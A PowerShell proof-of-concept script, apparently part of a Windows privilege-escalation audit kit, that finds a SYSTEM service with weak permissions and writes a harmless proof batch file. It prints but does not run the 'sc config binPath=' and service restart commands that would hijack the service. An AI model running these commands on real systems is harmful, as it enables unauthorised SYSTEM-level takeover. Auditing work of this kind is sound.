# PoC: Weak service permissions — simulation (does not modify services)
param([string]$ServiceName = "")
. "$PSScriptRoot\..\_common.ps1"
Write-Host "`n[02] Weak Service Permissions PoC`n" -ForegroundColor Cyan

$vuln = & "$PSScriptRoot\check.ps1" | Where-Object { $_.Account -match "System|LocalSystem" }
if ($ServiceName) { $vuln = $vuln | Where-Object Service -eq $ServiceName }

if (-not $vuln) {
    Write-PocResult "No exploitable weak SYSTEM service found for simulation" "OK"
    exit 0
}

$target = $vuln[0]
$pocExe = Join-Path $env:TEMP "privesc_poc_svc.exe.bat"
@"
@echo off
echo SERVICE PRIVESC POC EXECUTED AS %USERNAME% > "C:\ProgramData\PrivEscPOC\proof.txt"
"@ | Set-Content $pocExe -Encoding ASCII

Write-PocResult "Vulnerable service: $($target.Service)" "VULN"
Write-Host "Exploit commands (DO NOT run without approval):"
Write-Host "  sc config $($target.Service) binPath= `"$pocExe`""
Write-Host "  sc stop $($target.Service) && sc start $($target.Service)"

$marker = Write-PocProof -Scenario "02-weak-service-permissions" -Extra "Target service: $($target.Service)`nExploit not executed — marker only"
Write-PocResult "Marker: $marker" "INFO"